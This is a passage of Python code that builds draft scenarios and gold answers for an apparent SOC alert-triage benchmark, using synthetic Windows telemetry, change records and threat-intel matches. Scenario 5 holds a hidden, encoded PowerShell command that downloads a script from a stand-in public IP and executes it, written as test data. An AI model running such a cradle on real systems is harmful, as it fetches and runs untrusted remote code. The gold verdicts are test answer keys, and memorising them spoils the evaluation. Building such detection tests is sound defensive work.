    "aggregation_path": ("AGG-2.0: the only supported malicious-indicative label (U obfuscated_command) is on a FULL-covered root with "
                         "no uncovered red flag -> explained; no M; no unexplained U; >= 1 FULL-covered behaviour; no telemetry gap "
                         "-> V3 benign."),
    "compromise_path": "V3 -> none_observed.",
    "triage_path": "TRIAGE-2.0 T4 low: no unexplained indicator, no uncovered red flag.",
    "evidence_for": [
        {"claim": "the exact script that ran is the approved script", "refs": [f"{ds}:1", f"{ds}:3"], "check": "sha256(decoded command) == approved script_sha256"},
        {"claim": "the SCCM client recorded running that deployment", "refs": [f"{ds}:2"], "check": "ScriptGuid == deployment_id, ScriptHash == approved hash"},
        {"claim": "host, time, principal and mechanism are all within the declared scope", "refs": [f"{ds}:1", f"{ds}:3"], "check": "CTX dimensions all match"},
        {"claim": "no download, hidden window, public destination or user-writable write", "refs": [f"{ds}:3", f"{ds}:4"], "check": "RF1-RF7 empty"}],
    "evidence_against": [
        {"claim": "encoded PowerShell with ExecutionPolicy Bypass is common in attacks; benign here only because the exact action is approved",
         "refs": [f"{ds}:3"]},
        {"claim": ("SCCM abuse with a stolen site-admin account would also produce a matching agent log; detecting it needs SCCM "
                   "server-side audit (who approved/created the script), which is not in the scenario"), "refs": [f"{ds}:1", f"{ds}:2"]}],
    "telemetry_gaps": [
        "no PowerShell script-block logging (content is known from the decoded command, so this does not block the verdict)",
        "no SCCM server-side audit of who authored and approved the script",
        "no CcmExec process-creation record (long-running service; its process identity comes from Sysmon ProcessGuid)"],
    "what_would_change": [
        "decoded script hash not in the approved list -> CONTRADICTED -> RF7 + unexplained U on one root -> insufficient_evidence, triage high",
        "no scope_principals / no approved_actions in the change -> PARTIAL -> not an explanation -> insufficient_evidence",
        "a public destination, cradle or hidden window from PID 7120 not entailed by the approved script -> uncovered red flag -> not benign"],
    "alternative_outcomes": {
        "benign": "selected: exact action approved and observed through two independent sources (Sysmon, SCCM client log)",
        "insufficient_evidence": "if any coverage dimension were undeclared or mismatched",
        "conflicting": "not reachable: no strong or pattern-level malicious evidence",
        "malicious": "not reachable"},
    "label_sensitivity": {"c4_vs_c1": "INVARIANT (rev 4)", "reachable_verdicts": ["benign"],
                          "reason": ("every supportable malicious-indicative label falls on the FULL-covered root and is explained; "
                                     "the rev-3 characterisation condition V3(e) is removed (benign now depends on deterministic "
                                     "coverage, not on model characterisation), and a bare connection no longer supports "
                                     "ingress_tool_transfer"),
                          "d0_labels": {"G1": ["obfuscated_command", "command_interpreter_execution", "sanctioned_admin_activity"], "G2": ["unknown_behaviour"]},
                          "d0_verdict": "benign", "d0_equals_gold": True, "c4_can_beat_d0": False},
    "changes_from_v1": [
        "change record now declares principal (SYSTEM), mechanism image, approved script hash and deployment id; no wildcard dimensions",
        "SCCM client agent_execution_log record added as an independent observation of the deployment (context record, not classified)",
        "Sysmon ProcessGuids and EventRecordIDs added (stable process identity; dedup keys)",
        "change record no longer carries a hostname (it is not host telemetry)",
        "label sensitivity reassessed: invariant under rev 4"],
    "open_questions": ["Is SCCM Scripts.log realistic as a structured context record with ScriptGuid and ScriptHash?"],
    "events": evs})

# 3 ---------------------------------------------------------------------------------------- truncated encoded PowerShell
ds = "v2draft03_ps_insufficient"
full = b64ps("$s='" + "A" * 60 + "'; Write-Output $s")
cmd3 = "powershell.exe -NoProfile -EncodedCommand " + full[:57]   # truncated by the log pipeline to 57 base64 characters
evs = [
    ev(ds, 1, "2026-03-18T15:42:10Z", event_id=4688, hostname="ws31", username="CORP\\mlee", process_name=PS, process_id=9012,
       parent_process=r"C:\Windows\explorer.exe", parent_process_id=4410, command_line=cmd3,
       provider="Microsoft-Windows-Security-Auditing", channel="Security", category="process_creation",
       metadata={"EventRecordID": 3310457, "CommandLineTruncated": True, "SubjectLogonId": "0x51A2C"}),
    ev(ds, 2, "2026-03-18T15:42:10Z", hostname="ws31", provider="AEGIS-collector", category="telemetry_gap",
       metadata={"missing": ["network", "file", "sysmon", "powershell_scriptblock"], "gap_start": "2026-03-18T00:00:00Z",
                 "gap_end": "2026-03-19T00:00:00Z", "note": "legacy build; only Security 4688 is collected"}),
]
f3 = command_features(cmd3)
prefix3 = partial_decode_prefix(cmd3)
assert f3.encoded_command and decode_encoded_command(cmd3) is None and not f3.hidden_window and not f3.download_cradle
assert len(full[:57]) % 4 == 1 and prefix3 == "$s='" + "A" * 17, prefix3     # 56 of 57 chars decode; the 57th cannot
rf3 = red_flags(evs)
assert not rf3
S.append({
    "draft_id": ds, "title": "User-launched encoded PowerShell with a truncated, partially decodable payload and no other telemetry",
    "gold": {"verdict": "insufficient_evidence", "compromise_assessment": "undetermined", "triage_priority": "high"},
    "telemetry_groups": [
        {"group": "G1", "event_uids": [f"{ds}:1"], "behaviour_instance": "process start (4688; identity host+PID+start+image, no ProcessGuid)",
         "summary": "explorer.exe -> powershell -NoProfile -EncodedCommand <truncated; 56-char prefix decodes to $s='AAAA...>",
         "expected_labels": ["obfuscated_command"],
         "acceptable_labels": ["obfuscated_command", "command_interpreter_execution", "insufficient_information"],
         "incorrect_labels_note": "ingress_tool_transfer is unsupported (no download indicator in the readable text); normal_user_activity is unsupported"}],
    "context_records": [{"record": "X1", "event_uids": [f"{ds}:2"], "kind": "telemetry_gap",
                         "facts": "no network, file, Sysmon or script-block telemetry for ws31 on 2026-03-18"}],
    "context_applicability": [],
    "decoding": {"payload_chars": 57, "valid_base64_prefix_chars": 56, "prefix_decoded": prefix3,
                 "status": "PARTIALLY DECODABLE, UNINFORMATIVE PREFIX",
                 "reason": ("57 = 1 (mod 4) is not a valid base64 length, so the full payload cannot be decoded (the v1 builder "
                            "comment 'odd UTF-16 length' was wrong). The first 56 characters decode to a variable assignment of "
                            "repeated 'A'; the remainder of the script is absent from the log.")},
    "provenance": {"process_identities": {f"{ds}:1": process_identity(evs[0], evs)}},
    "expected_indicators": [{"id": "U-obfuscated_command", "tier": "suspicious", "refs": [f"{ds}:1"], "explained_by": None}],
    "expected_red_flags": rf_view(rf3),
    "aggregation_path": ("AGG-2.0: one unexplained U on one root; no second independent indicator; no red flag; no legitimate "
                         "context; telemetry gap -> V4 insufficient_evidence."),
    "compromise_path": "V4 -> undetermined.",
    "triage_path": ("TRIAGE-2.0 T2 high: unexplained U with a visibility limitation (truncated, only partially decodable command "
                    "AND a telemetry gap for the host)."),
    "evidence_for": [
        {"claim": "an interactive user launched encoded PowerShell", "refs": [f"{ds}:1"], "check": "parent explorer.exe, -EncodedCommand"},
        {"claim": "its content cannot be established: only an uninformative prefix decodes", "refs": [f"{ds}:1"],
         "check": "full decode fails (invalid length); 56-char prefix -> $s='AAAAAAAAAAAAAAAAA; CommandLineTruncated"},
        {"claim": "follow-on activity can be neither confirmed nor refuted", "refs": [f"{ds}:2"], "check": "telemetry_gap covers the day"}],
    "evidence_against": [
        {"claim": "many SOCs escalate encoded user-launched PowerShell immediately; that is a triage decision (high here), not proof of malice",
         "refs": [f"{ds}:1"]},
        {"claim": "the readable prefix is benign-looking, which is weak evidence either way", "refs": [f"{ds}:1"]}],
    "telemetry_gaps": ["full command line (EDR or Sysmon would not truncate at this length)", "PowerShell script-block logging (4104)",
                       "network and file telemetry for ws31", "user interview / ticket for mlee"],
    "what_would_change": [
        "a full decode showing a download+execute cradle, or a public connection from this process instance -> second indicator -> malicious",
        "a FULL-covering change/approval for this exact command -> explained -> benign (if no gap and no red flag)",
        "a full decode showing a harmless script, with full telemetry and no other indicator -> still insufficient (benign needs positive context; decision D-6)"],
    "alternative_outcomes": {
        "insufficient_evidence": "selected", "malicious": "not reachable without a second independent indicator",
        "benign": "not reachable: no legitimate context", "conflicting": "not reachable"},
    "label_sensitivity": {"c4_vs_c1": "INVARIANT", "reachable_verdicts": ["insufficient_evidence"],
                          "reason": "all supportable labels sit on one event/root (one indicator); unsupported labels are dropped",
                          "d0_labels": {"G1": ["obfuscated_command", "command_interpreter_execution"]}, "d0_verdict": "insufficient_evidence",
                          "d0_equals_gold": True, "c4_can_beat_d0": False},
    "changes_from_v1": ["payload described as partially decodable with an uninformative prefix; decode facts asserted",
                        "EventRecordID added; telemetry gap given an explicit time range and script-block logging",
                        "verdict and high triage retained after re-derivation"],
    "open_questions": ["Should 'partially decodable' count as a visibility limitation (current) only when the decodable part is uninformative?"],
    "events": evs})

# 4 ---------------------------------------------------------------------------------------- signed backup agent vs TI
ds = "v2draft04_backup_agent_ti"
agent = r"C:\Program Files\BackupVendor\bvagent.exe"
evs = [
    ev(ds, 1, "2026-03-19T18:00:00Z", provider="ITSM", category="change_record",
       metadata={"change_id": "CHG-2310", "status": "approved", "window_start": "2026-03-20T00:00:00Z", "window_end": "2026-03-20T04:00:00Z",
                 "scope_hosts": ["srv12"], "scope_principals": ["NT AUTHORITY\\SYSTEM"], "mechanism": "vendor installer",
                 "mechanism_images": ["bvsetup.exe"], "publisher": "BackupVendor Ltd",
                 "approved_actions": [{"action_type": "package_install", "package": "BackupVendor Agent", "from_version": "9.3",
                                       "to_version": "9.4.0.112", "installer_image": "bvsetup.exe"}],
                 "description": "Backup agent upgrade 9.3 -> 9.4"}),
    ev(ds, 2, "2026-03-20T01:05:12Z", event_id=1, hostname="srv12", username="NT AUTHORITY\\SYSTEM", process_name=agent, process_id=3320,
       parent_process=r"C:\Windows\System32\services.exe", parent_process_id=712, command_line=f'"{agent}" --sync --profile nightly',
       provider="Microsoft-Windows-Sysmon", channel="Microsoft-Windows-Sysmon/Operational", category="process_creation",
       metadata={"EventRecordID": 772031, "ProcessGuid": "{5a0e9c21-4b2f-65fa-3c01-000000002a00}", "Signed": True,
                 "SignatureStatus": "Valid", "Publisher": "BackupVendor Ltd", "FileVersion": "9.4.0.112"}),
    ev(ds, 3, "2026-03-20T01:05:20Z", event_id=3, hostname="srv12", username="NT AUTHORITY\\SYSTEM", process_name=agent, process_id=3320,
       source_ip="10.40.1.12", dest_ip="198.51.100.200", dest_port=8443, provider="Microsoft-Windows-Sysmon",
       channel="Microsoft-Windows-Sysmon/Operational", category="network_connection",
       metadata={"EventRecordID": 772032, "ProcessGuid": "{5a0e9c21-4b2f-65fa-3c01-000000002a00}"}),
    ev(ds, 4, "2026-03-20T01:06:00Z", provider="ThreatIntel", category="threat_intel_match", dest_ip="198.51.100.200",
       metadata={"feed": "community-c2-list", "indicator": "198.51.100.200", "indicator_type": "ipv4", "match_type": "exact",
                 "matched_on": "observed_connection", "matched_event": f"{ds}:3", "first_seen": "2026-03-02",
                 "last_seen": "2026-03-18", "confidence": "medium", "source_reliability": "community_unverified",
                 "threat_tags": ["suspected_c2"], "shared_infrastructure": None, "sightings": 3}),
    ev(ds, 5, "2026-03-01T00:00:00Z", provider="VendorDocs", category="endpoint_reference",
       metadata={"publisher": "BackupVendor Ltd", "process": "bvagent.exe", "list_version": "2026-03-01",
                 "covers_versions": ["9.3"], "endpoints": ["203.0.113.40", "203.0.113.41"]}),
]
U = by_uid(evs)
f4 = command_features(evs[1]["command_line"])
assert not f4.encoded_command and not f4.download_cradle and not f4.hidden_window
cov4, dims4 = change_applicability(U[f"{ds}:1"], U[f"{ds}:2"])
assert cov4 == "UNRELATED" and dims4["mechanism"] == "mismatch", (cov4, dims4)       # change covers the installer, not the sync
el4, eldims4 = endpoint_list_applicability(U[f"{ds}:5"], U[f"{ds}:3"], U[f"{ds}:2"])
assert el4 == "NOT_COVERING" and eldims4["version"] == "mismatch", (el4, eldims4)    # 9.3 list, 9.4 agent
rf4 = red_flags(evs, applicable_lists=[(U[f"{ds}:5"], el4)])
assert rf4 == {}, rf4                                                                 # stale list -> no RF6; no other red flag
tier4, age4 = ti_tier(U[f"{ds}:4"], U[f"{ds}:3"])
assert tier4 == "medium" and 2.0 <= age4 < 2.1, (tier4, age4)
prov4 = U[f"{ds}:2"]["metadata"]["SignatureStatus"] == "Valid" and base(U[f"{ds}:2"]["parent_process"]) == "services.exe"
assert prov4
S.append({
    "draft_id": ds, "title": "Signed backup agent (just upgraded to 9.4) connects to an IP a community feed lists as suspected C2",
    "gold": {"verdict": "insufficient_evidence", "compromise_assessment": "undetermined", "triage_priority": "high"},
    "telemetry_groups": [
        {"group": "G1", "event_uids": [f"{ds}:2"], "behaviour_instance": "process start of bvagent.exe 9.4 (ProcessGuid ...2a00)",
         "summary": "validly signed bvagent.exe 9.4 started by services.exe with --sync --profile nightly",
         "expected_labels": ["trusted_signed_software"], "acceptable_labels": ["trusted_signed_software", "sanctioned_admin_activity", "unknown_behaviour"]},
        {"group": "G2", "event_uids": [f"{ds}:3"], "behaviour_instance": "network flow of that process instance",
         "summary": "bvagent.exe -> 198.51.100.200:8443 (public)",
         "expected_labels": ["unknown_behaviour"],
         "acceptable_labels": ["unknown_behaviour", "insufficient_information", "trusted_signed_software"],
         "acceptable_labels_c3_c4": ["unknown_behaviour", "insufficient_information", "trusted_signed_software", "known_malicious_indicator"],
         "incorrect_labels_note": ("ingress_tool_transfer is unsupported (no download indicator, no transfer record). "
                                   "known_malicious_indicator is acceptable only in C3/C4, whose summary may show the TI tier; it "
                                   "carries no weight because the TI tier already counts label-free.")}],
    "context_records": [
        {"record": "X1", "event_uids": [f"{ds}:1"], "kind": "change_record", "facts": "approved CHG-2310 covers INSTALLING 9.4 via bvsetup.exe"},
        {"record": "X2", "event_uids": [f"{ds}:4"], "kind": "threat_intel_match",
         "facts": "TI tier MEDIUM: exact IPv4 match on event 3; last_seen 2.05 days before; confidence medium; community_unverified; sharing unknown"},
        {"record": "X3", "event_uids": [f"{ds}:5"], "kind": "endpoint_reference",
         "facts": "vendor endpoint list (2026-03-01) covers agent 9.3 only; observed agent is 9.4 -> NOT_COVERING"}],
    "context_applicability": [
        {"record": "X1", "applies_to": f"{ds}:2", "result": cov4, "dimensions": dims4,
         "note": ("the change approves the package installation by bvsetup.exe; the observed action is the agent's own nightly sync. "
                  "The upgrade does not cover --sync --profile nightly or its network destinations.")},
        {"record": "X3", "applies_to": f"{ds}:3", "result": el4, "dimensions": eldims4,
         "note": "a list for 9.3 says nothing about 9.4 endpoints: neither coverage nor RF6"}],
    "provenance": {"process_provenance_verified": prov4,
                   "note": ("valid BackupVendor signature + services.exe parent establish that the binary is the vendor's agent "
                            "(process provenance). They do NOT establish that this connection was approved.")},
    "threat_intel_specification": {
        "exactness": "exact IPv4 equality with the observed dest_ip", "relevance": "matched_on observed_connection, matched_event = event 3",
        "freshness": "last_seen 2026-03-18 -> 2.05 days before the connection (no flooring)",
        "confidence": "feed-assigned medium", "source_reliability": "community_unverified", "shared_infrastructure": "unknown -> caps at medium",
        "tier": tier4, "independence": ("the TI match is an external statement about the destination observable OBS:198.51.100.200. "
                                        "It is the ONLY indicator on that observable; no red flag on the same destination is counted")},
    "expected_indicators": [{"id": "U-TI-medium", "tier": "suspicious", "refs": [f"{ds}:4", f"{ds}:3"], "root": "OBS:198.51.100.200",
                             "label_free": True, "explained_by": None}],
    "expected_red_flags": rf_view(rf4),
    "aggregation_path": ("AGG-2.0: one unexplained U (TI medium, label-free) on one observable root; no red flag (stale list gives no "
                         "RF6); no second independent indicator -> no M; no FULL-covered behaviour (change UNRELATED to the sync, "
                         "list NOT_COVERING) -> not benign -> V4 insufficient_evidence."),
    "compromise_path": "V4 -> undetermined.",
    "triage_path": ("TRIAGE-2.0 T2 high: unexplained U with a visibility limitation (reference data does not cover the observed "
                    "agent version)."),
    "evidence_for": [
        {"claim": "a medium-quality TI listing matches the observed destination exactly and recently", "refs": [f"{ds}:3", f"{ds}:4"], "check": "TI tier medium"},
        {"claim": "no applicable legitimate context covers the observed connection", "refs": [f"{ds}:1", f"{ds}:5"], "check": "X1 UNRELATED; X3 NOT_COVERING"},
        {"claim": "the process is the genuine vendor agent (provenance only)", "refs": [f"{ds}:2"], "check": "SignatureStatus Valid; Publisher match; parent services.exe"}],
    "evidence_against": [
        {"claim": "malicious reading: a compromised 9.4 package would look exactly like this", "refs": [f"{ds}:2", f"{ds}:3"]},
        {"claim": "benign reading: 9.4 may use a new vendor endpoint and the community listing may be a false positive", "refs": [f"{ds}:4", f"{ds}:5"]}],
    "telemetry_gaps": ["vendor endpoint list for 9.4", "hash of the installed 9.4 binary vs the vendor's published hash",
                       "DNS query / TLS SNI for the connection", "shared-infrastructure status and owner of 198.51.100.200",
                       "bytes transferred and session duration (flow or proxy record)"],
    "what_would_change": [
        "a 9.4 vendor list containing 198.51.100.200 -> network BI FULL-covered -> TI medium explained -> benign (no gap, no red flag)",
        "a 9.4 vendor list NOT containing it -> RF6 on OBS:198.51.100.200; same observable as the TI match -> still one indicator -> insufficient, triage high",
        "a HIGH-tier TI match (vetted source, high confidence, sharing false) -> S2 -> malicious if no FULL coverage; conflicting if a 9.4 list covers the destination",
        "an independent indicator on another root (e.g. bvagent spawning an interpreter) -> M -> malicious"],
    "alternative_outcomes": {
        "insufficient_evidence": "selected: one medium-quality suspicious indicator, no applicable context either way",
        "conflicting": ("rejected: v1 reached it only by applying a 9.3 endpoint list to a 9.4 agent (RF6) and counting that red flag as "
                        "independent of the TI match about the same destination; both steps are invalid under rev 4"),
        "malicious": "rejected: medium-tier TI alone never establishes M",
        "benign": "rejected: no legitimate context covers the connection; signature + parent are provenance only"},
    "label_sensitivity": {"c4_vs_c1": "INVARIANT", "reachable_verdicts": ["insufficient_evidence"],
                          "reason": "the only indicator is label-free; no supportable label adds an independent indicator",
                          "d0_labels": {"G1": ["trusted_signed_software"], "G2": ["unknown_behaviour"]},
                          "d0_verdict": "insufficient_evidence", "d0_equals_gold": True, "c4_can_beat_d0": False},
    "changes_from_v1": [
        "gold verdict conflicting -> insufficient_evidence after re-derivation (reasons recorded under alternative_outcomes)",
        "endpoint list now declares covers_versions; a list that does not cover the observed version yields neither coverage nor RF6",
        "change record declares installer image and principal: it covers the upgrade, not the nightly sync",
        "TI freshness computed without flooring; relevance checks matched_event",
        "dataset renamed (v2draft04_backup_agent_ti); ProcessGuids and EventRecordIDs added"],
    "open_questions": ["Should a vendor endpoint list be able to explain a MEDIUM-tier TI match (current proposal) or only remove RF6?"],
    "events": evs})

# 5 ---------------------------------------------------------------------------------------- change window + public download-and-execute
ds = "v2draft05_change_window_public_download"
script5 = ("(New-Object Net.WebClient).DownloadFile('http://198.51.100.23/inv.ps1','C:\\Users\\Public\\inv.ps1'); "
           "& 'C:\\Users\\Public\\inv.ps1'")
cmd5 = "powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand " + b64ps(script5)
G5 = "{3e7d2b90-88c1-65fd-7d02-000000003f00}"
evs = [
    ev(ds, 1, "2026-03-21T15:00:00Z", provider="ITSM", category="change_record",
       metadata={"change_id": "CHG-2335", "status": "approved", "window_start": "2026-03-22T09:00:00Z", "window_end": "2026-03-22T13:00:00Z",
                 "scope_hosts": ["ws44"], "mechanism": "SCCM", "mechanism_images": ["ccmexec.exe"],
                 "description": "SCCM inventory script rollout"}),
    ev(ds, 2, "2026-03-22T10:21:07Z", event_id=1, hostname="ws44", username="NT AUTHORITY\\SYSTEM", process_name=PS, process_id=6602,
       parent_process=CCM, parent_process_id=2210, command_line=cmd5, provider="Microsoft-Windows-Sysmon",
       channel="Microsoft-Windows-Sysmon/Operational", category="process_creation",
       metadata={"EventRecordID": 990411, "ProcessGuid": G5, "IntegrityLevel": "System"}),
    ev(ds, 3, "2026-03-22T10:21:09Z", event_id=3, hostname="ws44", username="NT AUTHORITY\\SYSTEM", process_name=PS, process_id=6602,
       source_ip="10.30.4.44", dest_ip="198.51.100.23", dest_port=80, provider="Microsoft-Windows-Sysmon",
       channel="Microsoft-Windows-Sysmon/Operational", category="network_connection",
       metadata={"EventRecordID": 990412, "ProcessGuid": G5}),
    ev(ds, 4, "2026-03-22T10:21:09Z", source_ip="10.30.4.44", dest_ip="198.51.100.23", dest_port=80, provider="WebProxy",
       category="proxy_http",
       metadata={"proxy_mode": "transparent", "method": "GET", "url": "http://198.51.100.23/inv.ps1", "status": 200,
                 "bytes_received": 4812, "content_type": "text/plain", "user_agent": None}),
    ev(ds, 5, "2026-03-22T10:21:10Z", event_id=11, hostname="ws44", username="NT AUTHORITY\\SYSTEM", process_name=PS, process_id=6602,
       provider="Microsoft-Windows-Sysmon", channel="Microsoft-Windows-Sysmon/Operational", category="file_creation",
       metadata={"EventRecordID": 990413, "ProcessGuid": G5, "TargetFilename": "C:\\Users\\Public\\inv.ps1"}),
]
U = by_uid(evs)
f5 = command_features(cmd5)
assert f5.encoded_command and f5.download_cradle and f5.hidden_window and f5.decoded_text == script5 and f5.ips == ["198.51.100.23"]
assert "iex" not in script5.lower() and "downloadfile" in script5.lower()           # v1 contradiction removed: the write is now entailed
p2 = p2_facts(U[f"{ds}:2"], evs)
assert p2["download_indicator"] and p2["execute_indicator"] and p2["connection_to_cradle_host_uids"] == [f"{ds}:3"]
assert p2["concealment"] == ["encoded_command", "hidden_window"]
assert p2["transfer_status"] == "transferred" and p2["transfer_evidence_uids"] == [f"{ds}:4", f"{ds}:5"], p2
assert entailed(U[f"{ds}:3"], evs) and entailed(U[f"{ds}:5"], evs)
assert len({process_identity(U[f"{ds}:{n}"], evs) for n in (2, 3, 5)}) == 1                 # one process instance
cov5, dims5 = change_applicability(U[f"{ds}:1"], U[f"{ds}:2"])
assert cov5 == "PARTIAL" and dims5["principal"] == "undeclared" and dims5["action"] == "undeclared", (cov5, dims5)
rf5 = red_flags(evs)
assert rf_view(rf5) == {f"{ds}:2": ["RF1_download_cradle", "RF2_hidden_window"],
                        f"{ds}:3": ["RF4_public_destination_of_encoded_or_cradle_process"],
                        f"{ds}:5": ["RF5_script_or_executable_in_user_writable_path"]}, rf5
assert rf_roots(rf5) == [f"PI:ws44|guid:{G5}"]                                                 # all red flags share ONE root
S.append({
    "draft_id": ds, "title": "During an approved SCCM change window, CcmExec-launched hidden PowerShell downloads a script from a public IP and runs it",
    "gold": {"verdict": "malicious", "compromise_assessment": "probable", "triage_priority": "critical"},
    "telemetry_groups": [
        {"group": "G1", "event_uids": [f"{ds}:2"], "behaviour_instance": "process start (ProcessGuid ...3f00)",
         "summary": "CcmExec -> powershell -WindowStyle Hidden -EncodedCommand (decodes to DownloadFile http://198.51.100.23/inv.ps1 -> C:\\Users\\Public\\inv.ps1; & that file)",
         "expected_labels": ["ingress_tool_transfer", "obfuscated_command"],
         "acceptable_labels": ["ingress_tool_transfer", "obfuscated_command", "command_interpreter_execution"],
         "incorrect_labels_note": "sanctioned_admin_activity is wrong for this group and carries no weight"},
        {"group": "G2", "event_uids": [f"{ds}:3", f"{ds}:4"], "behaviour_instance": "ONE network behaviour: the connection and its HTTP transaction",
         "summary": "powershell (same instance) -> 198.51.100.23:80; transparent proxy: GET /inv.ps1 200, 4,812 bytes",
         "expected_labels": ["ingress_tool_transfer"], "acceptable_labels": ["ingress_tool_transfer", "unknown_behaviour", "command_interpreter_execution"]},
        {"group": "G3", "event_uids": [f"{ds}:5"], "behaviour_instance": "file write at the path named in the command",
         "summary": r"powershell (same instance) creates C:\Users\Public\inv.ps1",
         "expected_labels": ["ingress_tool_transfer"], "acceptable_labels": ["ingress_tool_transfer", "unknown_behaviour"]}],
    "context_records": [{"record": "X1", "event_uids": [f"{ds}:1"], "kind": "change_record",
                         "facts": "approved CHG-2335: ws44, 09:00-13:00, mechanism SCCM/ccmexec.exe; NO principal, NO approved action/script, NO destinations"}],
    "context_applicability": [{"record": "X1", "applies_to": f"{ds}:2", "result": cov5, "dimensions": dims5,
                               "note": ("host, time and mechanism match, but the record does not declare the principal or the "
                                        "approved action. Undeclared dimensions are not wildcards, so the record cannot explain the "
                                        "activity and cannot make it conflicting.")}],
    "provenance": {"process_identity": p2["process_identity"],
                   "entailment": "destination 198.51.100.23 and path C:\\Users\\Public\\inv.ps1 both appear literally in the decoded command",
                   "red_flag_roots": rf_roots(rf5),
                   "note": ("RF1, RF2, RF4 and RF5 all derive from one command and its direct consequences: one provenance root, "
                            "counted once for triage and never as independent corroboration")},
    "download_and_execution": {
        "transfer": "established: proxy GET 200 with 4,812 bytes AND a file creation at the DownloadFile target by the same instance 1 s later",
        "content_identity": "NOT hash-verified: no file hash for inv.ps1 and no response hash from the proxy",
        "execution": ("instructed (& 'C:\\Users\\Public\\inv.ps1' in the same command) but NOT observed: the call runs inside the same "
                      "PowerShell process, so no new process is created; script-block logging is absent"),
        "v1_contradiction": ("v1 used IEX (DownloadString), which never writes a file, together with a file write it could not explain. "
                             "v2 uses DownloadFile to the written path, so the write is a direct, entailed consequence.")},
    "expected_indicators": [
        {"id": "P2", "tier": "correlated_pattern", "refs": [f"{ds}:2", f"{ds}:3", f"{ds}:4", f"{ds}:5"],
         "anchor": "G1 (the process-start group) labelled ingress_tool_transfer or obfuscated_command",
         "facts": "download + execute indicators; connection from the same instance to the cradle host within 2 s; concealment (encoded, hidden); transfer evidenced"}],
    "expected_red_flags": rf_view(rf5),
    "aggregation_path": ("AGG-2.0: P2 established (anchor on G1). The change record is PARTIAL for the process root (principal and action "
                         "undeclared), so no M constituent sits on a FULL-covered root -> V1 malicious. Red flags are not counted "
                         "toward M (P2 establishes it)."),
    "compromise_path": "P2 with transfer evidenced and execution instructed but not observed -> probable (COMP rule C-P2).",
    "triage_path": "TRIAGE-2.0 T1 critical: unexplained P2; compromise probable. Red-flag roots = 1.",
    "evidence_for": [
        {"claim": "a concealed download-and-execute command ran under the SCCM client", "refs": [f"{ds}:2"], "check": "decoded DownloadFile + &; encoded + hidden"},
        {"claim": "the download happened and content arrived", "refs": [f"{ds}:3", f"{ds}:4", f"{ds}:5"], "check": "connection, HTTP 200 4,812 bytes, file written at target"},
        {"claim": "no record approves this action", "refs": [f"{ds}:1"], "check": "CTX PARTIAL: principal and action undeclared"}],
    "evidence_against": [
        {"claim": "the activity falls inside an approved SCCM change window for this host and the parent is the SCCM client",
         "refs": [f"{ds}:1", f"{ds}:2"]},
        {"claim": "the fetched content is unknown; it may be a legitimate inventory script hosted on an unrecorded server", "refs": [f"{ds}:4"]},
        {"claim": "nobody has established who controls 198.51.100.23 (no TI, no ownership record)", "refs": [f"{ds}:3"]}],
    "telemetry_gaps": ["PowerShell script-block logging (would show inv.ps1 content and its execution)", "hash of inv.ps1",
                       "SCCM server-side record of which script CHG-2335 deployed (script hash / ScriptGuid)",
                       "SCCM client Scripts.log for ws44", "ownership and reputation of 198.51.100.23"],
    "what_would_change": [
        "the change declaring SYSTEM and the exact script hash of THIS command (destination entailed) -> FULL coverage of the root -> P2 explained -> benign if nothing else",
        "the change declaring a different approved script hash or an internal content source -> CONTRADICTED -> RF7 -> still malicious",
        "a HIGH-tier TI match on 198.51.100.23 while the command is FULLY approved -> S2 on a covered root -> conflicting",
        "no connection observed (only the command) -> P2 incomplete -> one U + same-root red flags -> insufficient_evidence, triage high",
        "script-block log showing inv.ps1 executing attacker actions -> compromise confirmed"],
    "alternative_outcomes": {
        "malicious": "selected: established P2 with no record approving the action",
        "conflicting": ("rejected: v1 chose it because the change matched host and time; under rev 4 a record that does not declare the "
                        "action or principal is PARTIAL and is not legitimate context for that action"),
        "insufficient_evidence": "reached only if the model supplies no supported anchor label on G1",
        "benign": "rejected: no FULL coverage; uncovered red flags"},
    "label_sensitivity": {"c4_vs_c1": "SENSITIVE", "reachable_verdicts": ["malicious", "insufficient_evidence"],
                          "d0_labels": {"G1": ["ingress_tool_transfer", "obfuscated_command", "command_interpreter_execution"],
                                        "G2": ["unknown_behaviour"], "G3": ["unknown_behaviour"]},
                          "d0_verdict": "malicious", "d0_equals_gold": True, "c4_can_beat_d0": False},
    "changes_from_v1": [
        "gold verdict conflicting -> malicious, caused by the rule change (undeclared scope is no longer a wildcard), not by new data",
        "command changed from IEX DownloadString (no disk write) to DownloadFile + execute, so the file write is entailed (removes the v1 contradiction)",
        "transparent-proxy record added: content transfer is evidenced (HTTP 200, bytes > 0), not inferred from a TCP connection",
        "the benign hypothesis 'organisation-owned public server' is not used as evidence",
        "compromise undetermined -> probable; triage critical retained",
        "ProcessGuids and EventRecordIDs added; dataset renamed"],
    "open_questions": ["Is 'probable' correct when execution is instructed but not observed?",
                       "Should a PARTIAL change matching host, time and mechanism raise triage beyond what P2 already gives?"],
    "events": evs})


# ================================================================================================ validators
def validate_scenario(s: dict) -> None:
    sid = s["draft_id"]
    for k in REQUIRED_SECTIONS:
        assert k in s, f"{sid}: missing required section {k}"
    assert s["gold"]["verdict"] in VERDICTS and s["gold"]["compromise_assessment"] in COMPROMISE \
        and s["gold"]["triage_priority"] in TRIAGE, f"{sid}: invalid gold enum {s['gold']}"
    for e in s["events"]:
        check_event(e)
    uids = [e["event_uid"] for e in s["events"]]
    assert len(uids) == len(set(uids)), f"{sid}: duplicate event uids"
    assert all(u.startswith(sid + ":") and e["dataset"] == sid for u, e in zip(uids, s["events"])), f"{sid}: foreign uid/dataset"
    keys = [dedup_key(e) for e in s["events"]]
    assert len(keys) == len(set(keys)), f"{sid}: duplicate record identities (PROV-1.0 dedup keys)"
    members = [u for g in s["telemetry_groups"] for u in g["event_uids"]] + [u for c in s["context_records"] for u in c["event_uids"]]
    assert sorted(members) == sorted(uids), f"{sid}: groups/context records must partition the events"
    U = by_uid(s["events"])
    for c in s["context_records"]:
        assert c["kind"] in CONTEXT_KINDS and all(U[u]["category"] == c["kind"] for u in c["event_uids"]), f"{sid}: context kind mismatch"
    for g in s["telemetry_groups"]:
        assert all(U[u]["category"] not in CONTEXT_KINDS for u in g["event_uids"]), f"{sid} {g['group']}: context record in a telemetry group"
        for k in ("expected_labels", "acceptable_labels", "acceptable_labels_c3_c4"):
            bad = set(g.get(k, [])) - LABELS
            assert not bad, f"{sid} {g['group']}: labels outside the taxonomy: {bad}"
        assert set(g["expected_labels"]) <= set(g["acceptable_labels"]), f"{sid} {g['group']}: expected not acceptable"
